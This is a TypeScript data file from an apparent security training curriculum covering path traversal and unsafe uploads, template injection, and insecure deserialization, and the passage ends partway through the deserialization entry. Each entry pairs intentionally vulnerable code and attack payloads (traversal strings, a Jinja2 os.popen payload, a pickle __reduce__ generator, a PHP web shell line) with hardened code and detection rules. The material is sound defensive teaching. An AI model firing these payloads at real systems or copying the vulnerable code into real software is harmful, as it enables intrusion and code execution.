import type { Technique } from "@/types/curriculum";

export const stage1bTechniques: Technique[] = [
  {
    id: 16,
    slug: "16-path-traversal-file-upload-hardening",
    stageId: 1,
    title: "Path Traversal & Insecure File Upload Hardening",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Test for directory traversal and unsafe file uploads. Prevent them with strict file type checks, UUID-renamed files outside the web root, and malware scanning.",
    mentalModel:
      "Path traversal and unsafe upload are trust-boundary failures. User-controlled data (filenames, archive entry paths, Content-Type headers) reaches the server file system or a code execution handler. If code joins a user filename onto a base path, an attacker can walk out of the base directory. If the server trusts file extensions or magic bytes, an uploaded file can run as code. Defense removes user-controlled path segments. Store files with UUID names outside the web root. Canonicalize paths before prefix checks. Validate real file contents, never client-supplied headers.",
    instantExamples: {
      small:
        "Sending `GET /download?file=../../etc/passwd` joins `/var/app/invoices` with `../../etc/passwd`, escaping the base folder to read `/etc/passwd`.",
      tricky:
        "Checking `resolved.startsWith('/var/app/data')` without a trailing `path.sep` still permits access to a sibling folder like `/var/app/data-backup`.",
    },
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V5 File Handling",
      "CWE-22 Path Traversal",
      "CWE-434 Unrestricted Upload of Dangerous File Type",
    ],
    subtopics: [
      {
        title: "Path Canonicalization & Prefix Bypass Vectors",
        explanation:
          "Naive string filtering such as stripping '../' once fails against nested sequences ('....//'), double URL encoding ('%252e%252e%252f'), and mixed path separators on Windows. Real enforcement resolves the full canonical path on disk and asserts it begins with the canonical base directory plus a trailing separator.",
        keyMechanism:
          "Compare path.resolve() or fs.realpathSync() against baseDir + path.sep rather than substring matching raw input.",
        example:
          "`originalName.replaceAll('../', '')` turns `....//....//etc/passwd` into `../../etc/passwd`, whereas `fs.realpathSync(resolved).startsWith(baseDir + path.sep)` blocks both nested and `%252e%252e%252f` encodings.",
      },
      {
        title: "Zip Slip & Archive Extraction Attacks",
        explanation:
          "When servers unpack uploaded ZIP, TAR, or DOCX archives, individual entry headers can carry relative traversal paths like '../../../../etc/cron.d/backdoor' or symlink entries pointing outside the extraction directory. Extraction libraries that join entry names blindly overwrite arbitrary system files.",
        keyMechanism:
          "Reject archive entries containing symlinks or resolved destinations outside the canonical extraction root before writing any byte.",
        example:
          "Extracting a ZIP entry named `../../../../etc/cron.d/job` writes outside `/tmp/extract/` unless `path.resolve(root, entry).startsWith('/tmp/extract/')` is checked before opening the file.",
      },
      {
        title: "Content-Type Spoofing, Polyglots & Parser Confusion",
        explanation:
          "Client-supplied Content-Type headers and extensions can be forged trivially, while polyglot files combine valid image headers (e.g., GIF89a) with embedded PHP, JSP, or SVG JavaScript payloads. Even valid SVG or HTML uploads served inline under the application origin trigger stored XSS.",
        keyMechanism:
          "Inspect magic bytes, re-encode raster images (stripping metadata and polyglot trailers), serve downloads with Content-Disposition: attachment, and isolate uploads on a sandboxed domain.",
        example:
          "A file sent with `Content-Type: image/png` and `GIF89a` header bytes passes naive checks; re-encoding via `sharp(bytes).png().toBuffer()` drops trailing bytes into a clean raster PNG.",
      },
      {
        title: "Out-of-Webroot Storage & Malware Scanning Pipeline",
        explanation:
          "Storing uploads inside a web-accessible directory exposes them to handler execution (e.g., .htaccess overrides, Apache multi-extension parsing like shell.php.jpg). Production systems rename files to random UUIDs, store them in object storage or outside webroot, and scan asynchronously in a quarantine bucket.",
        keyMechanism:
          "Generate opaque server-side storage keys, enforce strict size and decompression limits, and block public access until AV/CDR checks pass.",
        example:
          "Renaming `avatar.php.jpg` to `550e8400-e29b-41d4-a716-446655440000.png` under `/var/app/private-uploads` keeps uploads outside `/var/www/public` so web handlers never run on original filenames.",
      },
    ],
    practicalExample: {
      title: "Canonical Path Containment and Safe Image Re-Encoding in Node.js",
      scenario:
        "An invoice and avatar service allows users to upload profile pictures and download generated PDFs by filename, risking arbitrary file read via '../' and web-shell upload via polyglot files.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "upload-vulnerable.ts",
        code: `import fs from "node:fs";
import path from "node:path";

const UPLOAD_DIR = "/var/www/app/public/uploads";

export function saveAndServeVulnerable(
  originalName: string,
  mimeHeader: string,
  bytes: Buffer
) {
  // Vulnerable 1: trusts client MIME header and keeps original extension inside webroot
  if (!["image/png", "image/jpeg"].includes(mimeHeader)) {
    throw new Error("Invalid file type");
  }
  // Vulnerable 2: naive "../" strip defeated by "....//shell.php"
  const cleaned = originalName.replaceAll("../", "");
  const dest = path.join(UPLOAD_DIR, cleaned);
  fs.writeFileSync(dest, bytes);
  return { url: \`/uploads/\${cleaned}\` };
}

export function readInvoiceVulnerable(fileParam: string) {
  // Vulnerable 3: no canonical prefix check allows "../../etc/passwd"
  const target = path.join("/var/app/invoices", fileParam);
  return fs.readFileSync(target);
}`,
        annotation:
          "Relies on client Content-Type, single-pass '../' stripping, webroot storage, and unverified path joins.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "upload-hardened.ts",
        code: `import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import sharp from "sharp";

const SAFE_VAULT = fs.realpathSync("/var/app/private-uploads");
const INVOICE_ROOT = fs.realpathSync("/var/app/invoices");

export async function saveAvatarHardened(bytes: Buffer) {
  if (bytes.length > 5 * 1024 * 1024) {
    throw new Error("Payload exceeds 5 MB limit");
  }
  // Verify actual image structure and re-encode to strip polyglot trailers and EXIF
  const cleanPng = await sharp(bytes, { limitInputPixels: 16_000_000 })
    .png({ compressionLevel: 9 })
    .toBuffer();

  const objectKey = \`\${crypto.randomUUID()}.png\`;
  const dest = path.join(SAFE_VAULT, objectKey);
  fs.writeFileSync(dest, cleanPng, { mode: 0o640 });
  return { objectKey };
}

export function readInvoiceHardened(fileParam: string): Buffer {
  if (!/^[a-zA-Z0-9_-]+\\.pdf$/.test(fileParam)) {
    throw new Error("Invalid filename format");
  }
  const resolved = path.resolve(INVOICE_ROOT, fileParam);
  const realTarget = fs.realpathSync(resolved);
  if (!realTarget.startsWith(INVOICE_ROOT + path.sep)) {
    throw new Error("Path traversal blocked");
  }
  return fs.readFileSync(realTarget);
}`,
        annotation:
          "Enforces pixel-bounded image re-encoding, UUID naming outside webroot, strict allowlist regex, and realpathSync prefix validation with trailing separator.",
      },
      walkthrough: [
        "saveAvatarHardened ignores original filenames and Content-Type headers, instead decoding and re-encoding the image through sharp with a pixel ceiling to neutralize polyglots and image bombs.",
        "The sanitized output is written under a fresh UUID filename inside /var/app/private-uploads outside the HTTP server webroot.",
        "readInvoiceHardened restricts input to an allowlisted PDF pattern, resolves symlinks via fs.realpathSync, and enforces a trailing path separator check so sibling directories like /var/app/invoices-backup cannot match.",
        "To verify, send `....//....//etc/passwd` and `%2e%2e%2f` variants to the invoice route. Both fail the regex with HTTP 400. Then plant a symlink inside `/var/app/invoices` that points to `/etc`. The realpath containment check rejects it even though the name passes the regex.",
      ],
    },
    caveats: [
      {
        title: "Prefix Check Without Trailing Separator",
        detail:
          "Checking resolvedPath.startsWith('/var/app/data') without adding path.sep allows access to sibling directory '/var/app/data-secrets/key.txt'. Always append path.sep before calling startsWith().",
        example:
          "`'/var/app/data-secrets/key.txt'.startsWith('/var/app/data')` evaluates to `true`, whereas checking `'/var/app/data/'` returns `false`.",
      },
      {
        title: "SVG Uploads Are Active XML/HTML Payloads",
        detail:
          "Treating image/svg+xml as a safe raster image enables stored XSS because browsers execute inline <script> tags and onload handlers inside SVGs when opened directly.",
        example:
          "Serving an uploaded `logo.svg` inline with `Content-Type: image/svg+xml` on the main app origin allows embedded browser scripts to run in that origin.",
      },
      {
        title: "Multi-Stage Image Processing Bombs",
        detail:
          "Calling an image decoder without memory and pixel caps allows a 50 KB compressed PNG or TIFF to decompress into gigabytes of RAM (decompression bomb DoS).",
        example:
          "Passing a small high-dimension PNG to `sharp(buf)` without `limitInputPixels` can exhaust worker memory during rasterization.",
      },
    ],
    edgeCases: [
      {
        title: "Zip Slip via Symlink + Traversal Entry",
        scenario:
          "An attacker uploads a ZIP containing a symlink 'link -> /etc' followed by a file 'link/cron.d/pwn', bypassing naive entry-name checks that only inspect '..' strings.",
        mitigation:
          "Disable symlink creation during extraction, resolve every destination parent with realpath before writing, and verify containment inside the extraction root.",
        example:
          "Packing `ln -s /etc/passwd leak.txt && zip --symlinks a.zip leak.txt` contains zero `..` strings yet redirects extraction outside `/tmp/extract/` unless symlink entries are rejected.",
      },
      {
        title: "Polyglot GIFAR / JPEG+PHP File",
        scenario:
          "An attacker prepends valid JPEG magic bytes (FF D8 FF E0) before '<?php system($_GET[0]); ?>' to pass file-signature validators like file-type or libmagic.",
        mitigation:
          "Fully re-encode images into a new canvas buffer with Pillow/sharp, store outside executable paths, and disable script execution in upload locations.",
        example:
          "Prepending JPEG magic bytes `FF D8 FF E0` before trailing script text passes `file-type` checks until `sharp(bytes).png().toBuffer()` re-encodes pixels onto a fresh canvas.",
      },
      {
        title: "Windows Trailing Dot and Alternate Data Streams",
        scenario:
          "On Windows, uploading `shell.asp.` or `shell.asp::$DATA` bypasses denylists that test whether the name ends in `.asp`. Win32 path normalization drops the trailing dot and `::$DATA` names the default NTFS stream, so the file lands on disk as `shell.asp` and IIS executes it.",
        mitigation:
          "Never use original filenames on disk; generate server-side UUIDs and enforce a strict extension allowlist.",
        example:
          "On NTFS, a trailing dot or stream suffix like `::$DATA` normalizes away at write time, defeating naive extension denylists unless server-generated UUID names are used.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "URI or query values on file, download, or export routes that contain `../`, `..\\`, `..%2f`, `%2e%2e`, `%252e`, `%c0%ae` or `%00`. Alert when one client sends more than 5 in a minute. False positive: internal DAST scanners and CMS editors that store relative links.",
        example:
          "`status=400 uri=/api/invoices?file=%252e%252e%252fconfig src=203.0.113.10 count_1m=12` triggers a traversal probing alert.",
      },
      {
        source: "Application logs",
        signal:
          "Rising count of `Path traversal blocked`, regex allowlist rejects, and `sharp` decode failures on the avatar route from one account or IP. Many decode failures in a row mean someone is testing polyglot or malformed images.",
        example:
          "`level=warn route=/api/avatar err=\"Input buffer contains unsupported image format\" userId=u_482 count_5m=9` flags malformed upload probing.",
      },
      {
        source: "Falco / Tetragon / EDR process telemetry",
        signal:
          "The web runtime (`node`, `php-fpm`, `w3wp.exe`) starts a shell, reads `/etc/passwd`, or writes files with `.php`, `.jsp`, `.aspx` or `.phtml` extensions under upload or webroot paths. Any hit is high severity.",
        example:
          "`rule=Unexpected_Web_Write proc=node target=/var/www/public/uploads/test.php severity=high` alerts on script-extension writes in webroot.",
      },
      {
        source: "Malware scanner / object storage events",
        signal:
          "ClamAV or CDR quarantine verdicts, and uploads where the declared `Content-Type` does not match the detected magic bytes. Also alert if a quarantine bucket object becomes public before its scan finishes. That means the control is drifting.",
        example:
          "`bucket=quarantine key=9c1a.bin declared=image/png detected=application/xml verdict=quarantined` flags a MIME mismatch.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Web Security Academy Path Traversal and File Upload labs (including polyglot web shell and race-condition upload labs), then build an isolated archive extractor with Zip Slip unit tests.",
      tools: ["Burp Suite Community", "ffuf", "ExifTool", "Sharp / Pillow", "ClamAV (clamd Docker image)"],
      verificationSteps: [
        "Submit '../../etc/passwd', '....//....//etc/passwd', and '%252e%252e%252f' against the hardened download handler and confirm HTTP 400/403.",
        "Upload a JPEG+PHP polyglot and an SVG containing <script>alert(1)</script>; confirm raster re-encoding strips trailing PHP bytes and SVGs are rejected or served as attachment on an isolated origin.",
        "Test an archive containing '../escape.txt' and symlink entries against your extractor and verify zero files are created outside the target directory.",
        "Upload the EICAR test file to the quarantine bucket and confirm the ClamAV step blocks it. Confirm the object never becomes public and the scanner verdict shows up in logs.",
      ],
    },
    relatedIds: [5, 6, 7, 15, 23],
  },
  {
    id: 17,
    slug: "17-ssti-csti-template-injection",
    stageId: 1,
    title: "Server-Side & Client-Side Template Injection (SSTI / CSTI)",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Inject template syntax into server engines or client frameworks. Attackers can escape sandboxes and run server code or browser scripts.",
    mentalModel:
      "Template engines compile dynamic strings into code on the server (Jinja2, Twig, Freemarker, Pug) or in the browser (AngularJS, Vue, Handlebars). If code concatenates user input into the template string itself, the attacker controls template syntax, not a data value. The engine then evaluates the injected expression. Server-side template injection (SSTI) can reach Remote Code Execution (RCE) through Python or Java reflection gadgets. Client-side template injection (CSTI) runs the expression in the victim page and yields cross-site scripting (XSS) even when HTML tags are escaped.",
    instantExamples: {
      small:
        "Sending `{{7*7}}` to an interpolated template renders `49` instead of literal braces, proving user input is compiled as template code.",
      tricky:
        "Even when HTML angle brackets are safely escaped server-side, `{{...}}` inside a client-mounted Vue or AngularJS container still evaluates as an expression.",
    },
    standards: [
      "OWASP Top 10:2025 A05 Injection",
      "OWASP ASVS 5.0 V1 Encoding and Sanitization",
      "CWE-1336 Improper Neutralization of Special Elements Used in a Template Engine",
      "CWE-94 Improper Control of Generation of Code",
    ],
    subtopics: [
      {
        title: "Polyglot Engine Fingerprinting",
        explanation:
          "Different template engines use distinct delimiters such as {{7*7}}, ${7*7}, #{7*7}, or <%= 7*7 %>. A structured probe sequence narrows down whether Jinja2, Twig, Mako, Freemarker, or ERB is running by observing arithmetic evaluation (49 vs '7777777') or syntax errors.",
        keyMechanism:
          "Probe with '${{<%[%\'\"}}%\\' and inspect error traces or arithmetic output ('7'*7 -> 7777777 in Jinja2 vs 49 in Twig).",
        example:
          "Evaluating `'7'*7` returns `7777777` in Python-backed engines like Jinja2 versus `49` in PHP-backed engines like Twig.",
      },
      {
        title: "Python MRO & Sandbox Escape Gadgets",
        explanation:
          "In Python engines like Jinja2, even when globals like os or open are absent, attackers traverse built-in object graphs using __class__.__mro__ or __init__.__globals__ to reach subprocess.Popen or os.popen. SandboxedEnvironment restricts dunder attributes, yet exposed helper objects or format strings can re-open paths.",
        keyMechanism:
          "Walk ''.__class__.__mro__[1].__subclasses__() to locate a loaded class exposing __init__.__globals__['__builtins__'].",
        example:
          "Evaluating `''.__class__.__mro__[1].__subclasses__()` inside an interpolated Jinja2 string enumerates loaded Python classes even when `os` is absent from template globals.",
      },
      {
        title: "Client-Side Template Injection (CSTI) Without Angle Brackets",
        explanation:
          "Applications that HTML-encode '<' and '>' safely prevent classic HTML XSS, yet if user text is rendered inside an ng-app, Vue mount point, or Handlebars template compiled client-side, payloads using only curly braces ({{constructor.constructor('alert(1)')()}}) execute JavaScript.",
        keyMechanism:
          "Server HTML escaping leaves '{{...}}' intact, which client-side template compilers subsequently evaluate as expressions.",
        example:
          "When server-rendered text containing `{{7*7}}` lands inside a client-compiled mount point, HTML encoding does not prevent expression evaluation.",
      },
      {
        title: "Safe Parameterized Rendering & Logic-Less Templates",
        explanation:
          "Never build template strings via f-strings, format(), or string concatenation; always load static template files and bind user values as named context arguments. For user-editable templates (e.g., email builders), run strictly logic-less engines like Mustache or isolated WebAssembly/Sandboxed environments.",
        keyMechanism:
          "Separate template compilation from untrusted data binding: render_template('msg.html', name=user_input).",
        example:
          "Calling `render_template('greet.html', name=user_input)` treats `{{7*7}}` as inert text and autoescapes HTML characters.",
      },
    ],
    practicalExample: {
      title: "Jinja2 SSTI via Dynamic Error Greeting and Safe Context Binding",
      scenario:
        "A Flask microservice builds a custom 404 page or greeting banner by interpolating the user's query string directly into a Jinja2 template string.",
      vulnerableOrAttack: {
        language: "python",
        filename: "ssti_vulnerable.py",
        code: `from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.get("/greet")
def greet():
    name = request.args.get("name", "guest")
    # Vulnerable: user input becomes part of the template source code
    template = f"<h1>Hello {name}!</h1>"
    return render_template_string(template)

# Attack payload (URL-encoded):
# /greet?name={{cycler.__init__.__globals__.os.popen('id').read()}}`,
        annotation:
          "Concatenating user input into render_template_string() compiles attacker expressions directly into Python bytecode.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "ssti_hardened.py",
        code: `from flask import Flask, request, render_template_string

app = Flask(__name__)

# Hardened: static template literal with autoescaping and bound context variable
GREET_TEMPLATE = "<h1>Hello {{ name }}!</h1>"

@app.get("/greet")
def greet():
    name = request.args.get("name", "guest")[:64]
    return render_template_string(GREET_TEMPLATE, name=name)`,
        annotation:
          "Passing name as a template variable prevents Jinja2 from parsing curly braces inside name and enables HTML autoescaping.",
      },
      walkthrough: [
        "In ssti_vulnerable.py, the f-string injects {{cycler.__init__.__globals__.os.popen('id').read()}} into the template string before Jinja2 parses it.",
        "Jinja2 evaluates cycler.__init__.__globals__, retrieves the os module reference, executes 'id', and renders command output inside <h1>.",
        "In ssti_hardened.py, GREET_TEMPLATE is a fixed constant string; {{ name }} performs a data lookup with autoescaping enabled, rendering attacker syntax as harmless literal text.",
        "Verify both versions with `curl 'http://localhost:5000/greet?name={{7*7}}'`. The vulnerable app returns `Hello 49!`. The hardened app returns `Hello {{7*7}}!`, which proves the input is data and not template code.",
      ],
    },
    caveats: [
      {
        title: "Jinja2 SandboxedEnvironment Is Not a Hard Security Boundary",
        detail:
          "Exposing custom objects, ORM models, or Flask request/config objects inside a SandboxedEnvironment often leaks reachable methods or attributes that bypass sandbox restrictions.",
        example:
          "Passing a Flask `config` object into a sandboxed template context can still expose secrets like `SECRET_KEY` without breaking out of Python.",
      },
      {
        title: "PDF Generators and Email Engines Often Wrap SSTI",
        detail:
          "Server-side HTML-to-PDF renderers and marketing email template previews frequently compile user-edited HTML through Twig, Handlebars, or Jinja2, exposing internal files or cloud metadata.",
        example:
          "An invoice footer preview rendered through a server template engine evaluates `{{7*7}}` inside the exported PDF even when the web UI escapes it.",
      },
      {
        title: "CSP Blocks Eval-Based CSTI Only Without unsafe-eval",
        detail:
          "Modern CSP without 'unsafe-eval' stops new Function() gadgets in client template compilers, whereas pre-compiled templates or gadgets using existing DOM sinks can still abuse CSTI.",
        example:
          "Leaving `'unsafe-eval'` in `script-src` allows runtime template compilers to evaluate injected expressions via `Function()`.",
      },
    ],
    edgeCases: [
      {
        title: "Filter Bypass When Dots and Underscores Are Blocked",
        scenario:
          "A WAF or naive regex blocks '.' and '_' characters, stopping standard __class__.__mro__ payloads.",
        mitigation:
          "Do not rely on denylist filtering; attackers use Jinja2 attr() filter with hex escapes ('\\x5f\\x5fclass\\x5f\\x5f') or request.args lookups. Always bind input as context data.",
        example:
          "Even when `.` and `_` are filtered out, Jinja2 `''|attr('\\x5f\\x5fclass\\x5f\\x5f')` resolves `__class__` identically; only static templates with bound context variables stop evaluation.",
      },
      {
        title: "Vue 2 / AngularJS In-DOM Template Compilation CSTI",
        scenario:
          "A backend renders user-supplied text containing '{{_c.constructor(\"alert(1)\")()}}' into a DOM element controlled by Vue 2 or AngularJS.",
        mitigation:
          "Avoid mounting client-side template frameworks over server-rendered user content; use v-pre or escape/strip template delimiters only as secondary defense.",
        example:
          "Rendering untrusted search terms inside `<div id=\"app\">` without `v-pre` causes Vue's in-DOM compiler to parse curly-brace directives.",
      },
      {
        title: "FreeMarker `?new()` and Twig Filter Callbacks",
        scenario:
          "Outside Python, the escape gadget differs per engine. In FreeMarker, `<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}` instantiates a class that runs OS commands. In older Twig, filters such as `map` or `filter` accept a PHP callable name.",
        mitigation:
          "In FreeMarker set `new_builtin_class_resolver` to `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` and disable `?api`. Keep Twig on a current release and enable its `SecurityPolicy` sandbox for any user-editable template. The primary fix is still to never compile user input as template source.",
        example:
          "Restricting FreeMarker's `new_builtin_class_resolver` to `ALLOWS_NOTHING_RESOLVER` blocks arbitrary utility class instantiation at template parse time.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Parameters or JSON fields that contain `{{`, `${`, `<%=`, `#{` together with `__class__`, `__globals__`, `__subclasses__`, `?new()` or `freemarker.template.utility`. False positive: markdown, code snippets and i18n strings that use curly braces.",
        example:
          "`route=/greet query=\"name=%7B%7B7*7%7D%7D\" rule=SSTI_Delimiter_Probe action=alert` flags template expression probing.",
      },
      {
        source: "Application error logs",
        signal:
          "`jinja2.exceptions.TemplateSyntaxError`, `UndefinedError`, FreeMarker `ParseException` or Twig `SyntaxError` raised on user-facing routes outside deploy windows. A polyglot probe such as `${{<%[%'\"}}%\\` reliably produces these errors.",
        example:
          "`exc=jinja2.exceptions.TemplateSyntaxError route=/greet msg=\"unexpected '%'\"` highlights user input reaching template compilation.",
      },
      {
        source: "EDR / Falco process telemetry",
        signal:
          "A Python, Java or PHP web worker starts `sh`, `bash`, `id`, `whoami` or `curl`. Template engines never need child processes, so any hit is high severity.",
        example:
          "`parent=gunicorn child=sh uid=www-data severity=critical` catches unexpected child-process execution from a web worker.",
      },
      {
        source: "CSP violation reports (report-to endpoint)",
        signal:
          "`script-src` violations with `blockedURI: eval` from pages that mount AngularJS or Vue. This often means a CSTI payload tried to reach `Function()`. False positive: legacy widgets that still use `eval`.",
        example:
          "`violated-directive=script-src blocked-uri=eval document-uri=/search` indicates a blocked dynamic evaluation attempt in the browser.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger SSTI labs across Jinja2, Freemarker, ERB, and Tornado, plus CSTI labs in AngularJS/Vue.",
      tools: ["Burp Suite Repeater", "tplmap / SSTImap", "Python Flask"],
      verificationSteps: [
        "Send '${{<%[%\'\"}}%\\' to input fields that reflect data in pages, emails, or PDF exports and observe parser exceptions.",
        "Confirm arithmetic evaluation ('{{7*7}}' returning '49' or '7777777') indicates template code execution rather than literal reflection.",
        "Verify refactored endpoints pass static templates and render '{{7*7}}' literally as text in the HTTP response.",
        "Run `semgrep --config p/flask --config p/python` in CI and confirm zero findings for `render_template_string` or `jinja2.Template` built from f-strings, `format()` or concatenation.",
      ],
    },
    relatedIds: [5, 6, 7, 8, 19],
  },
  {
    id: 18,
    slug: "18-insecure-deserialization-signing",
    stageId: 1,
    title: "Insecure Deserialization Testing & Signature Verification",
    type: "Both",
    difficulty: "Advanced",
    summary:
      "Exploit untrusted serialized objects, such as Java rO0 streams, to get remote code execution. Reject unsigned client serialization and use data-only formats instead.",
    mentalModel:
      "Native serialization formats (Java ObjectInputStream, Python pickle, PHP serialize, Ruby Marshal, .NET BinaryFormatter) encode state and type data. Parsing automatically calls lifecycle magic methods (readObject, __reduce__, __wakeup) before the application inspects the result. Attackers chain classes on the classpath into gadget chains. A harmless object rebuild then becomes arbitrary method calls or command execution. Safe designs never deserialize native objects at an untrusted boundary. Use strict data-only schemas (JSON or Protobuf), or verify an HMAC-SHA256 signature before deserializing.",
    instantExamples: {
      small:
        "Passing an untrusted Base64 cookie directly to `pickle.loads()` or `ObjectInputStream.readObject()` executes object reconstruction hooks before type checks run.",
      tricky:
        "Even JSON endpoints become vulnerable to type-confusion deserialization when global polymorphic typing like Jackson `enableDefaultTyping()` is turned on.",
    },
    standards: [
      "OWASP Top 10:2025 A08 Software or Data Integrity Failures",
      "OWASP ASVS 5.0 V1.5 Safe Deserialization",
      "CWE-502 Deserialization of Untrusted Data",
    ],
    subtopics: [
      {
        title: "Serialization Magic Fingerprints & Gadget Chains",
        explanation:
          "Binary streams expose recognizable headers: Java serialized streams start with AC ED 00 05 ('rO0AB' in Base64), .NET BinaryFormatter often begins with 'AAEAAAD/////', and PHP uses 'O:<len>:\"ClassName\":...'. When parsed, gadget libraries like Apache Commons Collections or Spring Beans execute commands during readObject() or hashCode().",
        keyMechanism:
          "Magic methods (__reduce__, readObject, __destruct) trigger automatically during unmarshaling before type casting occurs.",
        example:
          "Spotting `rO0AB` (Java) or `gASV` (Python pickle) in a client cookie signals binary object state crossing an untrusted boundary.",
      },
      {
        title: "JSON Polymorphic Type Confusion",
        explanation:
          "Even JSON parsers become vulnerable to deserialization RCE when polymorphic type handling is enabled globally (e.g., Jackson enableDefaultTyping(), Newtonsoft.Json TypeNameHandling.All, Fastjson autoType). Attacker-controlled '@class' or '$type' fields instantiate dangerous gadget classes.",
        keyMechanism:
          "Disable global polymorphic typing and restrict type resolution to explicit @JsonSubTypes allowlists of DTO classes.",
        example:
          "Replacing Jackson `enableDefaultTyping()` with an explicit `@JsonSubTypes` DTO allowlist rejects arbitrary `@class` type hints at parse time.",
      },
      {
        title: "HMAC Signature Verification Before Parsing",
        explanation:
          "If signed cookies or view-state tokens must carry structured state, verifying an HMAC-SHA256 tag over the exact serialized payload using constant-time comparison before calling any parser blocks tampering. Verification must precede deserialization, and signing keys must rotate without exposing legacy bypasses.",
        keyMechanism:
          "Verify HMAC(secret, payload) via hmac.compare_digest() prior to invoking the deserializer, or migrate to signed JSON.",
        example:
          "Flipping a single character in `payload_b64.sig_hex` causes `hmac.compare_digest()` to reject the token before `json.loads()` ever runs.",
      },
      {
        title: "JEP 290 Look-Ahead ObjectInputFilter & Data-Only Formats",
        explanation:
          "Where legacy Java RPCs cannot immediately migrate to JSON or gRPC/Protobuf, JEP 290 ObjectInputFilter enforces strict class allowlists, depth limits, and array bounds before class instantiation. Long-term hardening eliminates native serialization altogether.",
        keyMechanism:
          "Use JSON with strict schema validation (Zod/Pydantic) or Protobuf; where forced to use ObjectInputStream, apply a deny-by-default ObjectInputFilter.",
        example:
          "Configuring `jdk.serialFilter=com.example.dto.*;!*` rejects every non-allowlisted class before its `readObject()` method executes.",
      },
    ],
    practicalExample: {
      title: "Python Pickle RCE vs. HMAC-Signed JSON Session Validation",
      scenario:
        "A web application stores user preferences inside a Base64 cookie deserialized via Python's pickle module, allowing any user to forge a __reduce__ payload for RCE.",
      vulnerableOrAttack: {
        language: "python",
        filename: "deser_vulnerable.py",
        code: `import base64
import pickle

def load_prefs_vulnerable(cookie_b64: str) -> dict:
    raw = base64.b64decode(cookie_b64)
    # Vulnerable: pickle executes __reduce__ opcodes on untrusted bytes
    return pickle.loads(raw)

# Exploit generator (attacker side):
# class RCE:
#     def __reduce__(self):
#         import os
#         return (os.system, ("id",))
# payload = base64.b64encode(pickle.dumps(RCE())).decode()`,
        annotation:
          "pickle.loads() acts as a stack-based virtual machine that imports modules and invokes arbitrary callables during decoding.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "deser_hardened.py",
        code: `import base64
import hashlib
import hmac
import json
from pydantic import BaseModel, ConfigDict

SIGNING_KEY = b"replace-with-kms-managed-32byte-key"

class UserPrefs(BaseModel):
    model_config = ConfigDict(extra="forbid")
    theme: str
    items_per_page: int

def load_prefs_hardened(signed_cookie: str) -> UserPrefs:
    payload_b64, sig_hex = signed_cookie.split(".", 1)
    expected_sig = hmac.new(SIGNING_KEY, payload_b64.encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(sig_hex, expected_sig):
        raise ValueError("Invalid cookie signature")

    raw_json = base64.urlsafe_b64decode(payload_b64.encode()).decode("utf-8")
    data = json.loads(raw_json)
    return UserPrefs.model_validate(data)`,
        annotation:
          "Replaces pickle with data-only JSON, verifies HMAC-SHA256 with constant-time comparison before parsing, and validates fields against a strict Pydantic schema.",
      },
      walkthrough: [
        "In deser_vulnerable.py, pickle.loads() processes GLOBAL and REDUCE opcodes embedded by the attacker and immediately invokes os.system('id').",
        "In deser_hardened.py, hmac.compare_digest() verifies integrity over the Base64-encoded payload before any parsing occurs.",
        "Only after cryptographic authentication succeeds does json.loads() parse inert primitives, which UserPrefs.model_validate() validates against allowed types and extra='forbid'.",
        "Migration step: for one release, read old pickle cookies only to log and expire them (never call `pickle.loads`), issue new signed JSON cookies, then delete the legacy code path. Load `SIGNING_KEY` from KMS or a secret manager, not from source.",
      ],
    },
    caveats: [
      {
        title: "Signing Must Cover Algorithm and Key Version",
        detail:
          "Put a key ID in the signed envelope (for example `v1.<kid>.<payload>.<sig>`) so keys can rotate without downtime. Never accept unsigned payloads as a migration fallback. Never ship the signing key in a repo, container image or JS bundle. A leaked key lets anyone mint valid payloads, and if the format is still pickle that means RCE.",
        example:
          "Accepting both `v1.<kid>.<payload>.<sig>` and unsigned `<payload>` during a migration lets any client bypass HMAC verification by stripping `.sig` from the cookie.",
      },
      {
        title: "YAML Safe Loading Pitfall",
        detail:
          "In PyYAML, yaml.load(data, Loader=yaml.FullLoader) or UnsafeLoader has historically had Python object-construction bypasses; always use yaml.safe_load().",
        example:
          "Calling `yaml.safe_load()` restricts parsing to plain YAML scalars, lists, and maps while blocking custom Python object tags.",
      },
      {
        title: "Look-Ahead Denylists Break on New Gadget Classes",
        detail:
          "Denylisting known gadget classes (like InvokerTransformer) repeatedly fails as researchers discover new JDK and library gadgets; only strict allowlists or data-only formats hold.",
        example:
          "Denylisting only `!org.apache.commons.collections.functors.InvokerTransformer` leaves other classpath classes open, whereas `jdk.serialFilter=com.example.dto.*;!*` rejects every unlisted class.",
      },
    ],
    edgeCases: [
      {
        title: "Gadget Chain Inside GZIP-Compressed Streams",
        scenario:
          "A WAF inspects requests for 'rO0AB' Base64 prefixes, but the endpoint auto-decompresses GZIP payloads ('H4sI...') hiding the Java serialization header.",
        mitigation:
          "Remove ObjectInputStream from HTTP endpoints entirely rather than relying on edge signature WAF rules.",
        example:
          "Compressing a serialized stream with GZIP changes its Base64 prefix from `rO0AB` to `H4sI`, evading naive WAF string checks.",
      },
      {
        title: "PHP PHAR Deserialization via File Functions",
        scenario:
          "Calling file_exists('phar://uploads/avatar.jpg') parses embedded serialized metadata in a PHAR polyglot archive and triggers POP chains even without unserialize().",
        mitigation:
          "Reject 'phar://' stream wrappers in file path validators and disallow PHAR execution in php.ini or stream wrapper unregistering.",
        example:
          "Passing a `phar://` URI into `file_exists()` or `filesize()` parses archive metadata automatically unless stream wrappers are rejected.",
      },
      {
        title: "ASP.NET ViewState With a Leaked machineKey",
        scenario:
